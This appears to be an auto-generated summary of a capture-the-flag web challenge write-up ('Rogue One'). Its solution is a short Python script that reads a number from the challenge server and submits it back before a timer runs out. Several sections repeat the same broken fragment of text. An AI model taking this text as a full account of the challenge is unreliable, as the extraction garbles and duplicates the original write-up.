# Rogue One

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-359AA3A500AD0B43`
> Repository: siunam321/CTF-Writeups
> Original path: GuidePoint-Security-Oct27-2022/Web/Rogue-One/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/GuidePoint-Security-Oct27-2022/Web/Rogue-One/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** GuidePoint Security Oct 27 2022
**Difficulty:** 

## Description

Overall difficulty for me: Very easy In this challenge, we can start a docker instance:

## Concept

Overall difficulty for me: Very easy In this challenge, we can start a docker instance:

## Objective

Reproduce the documented solution for Rogue One and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Find the flag
- Find the flag (command 2)

## Tools

python, docker

## Phases

### flag_recovery: Find the flag

Home page: When we click the Begin here, it'll generate a random string: Too slow... Alright then, I'll write a python script to solve this: Output: We got the flag!

```py
#!/usr/bin/env python3

import requests

url = 'http://{target_ip}:38125/number/'

s = requests.Session()

r = s.get(url)
number = r.text

result = s.get(url + '?answer=' + number)
print(result.text)
```

### flag_recovery: Find the flag (command 2)

Home page: When we click the Begin here, it'll generate a random string: Too slow... Alright then, I'll write a python script to solve this: Output: We got the flag!

Documented artifact:
┌──(root🌸siunam)-[~/ctf/GuidePoint-Security-Oct27-2022/Web/Rogue-One]
└─# python3 solve.py
<REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `GuidePoint-Security-Oct27-2022/Web/Rogue-One/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/GuidePoint-Security-Oct27-2022/Web/Rogue-One/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
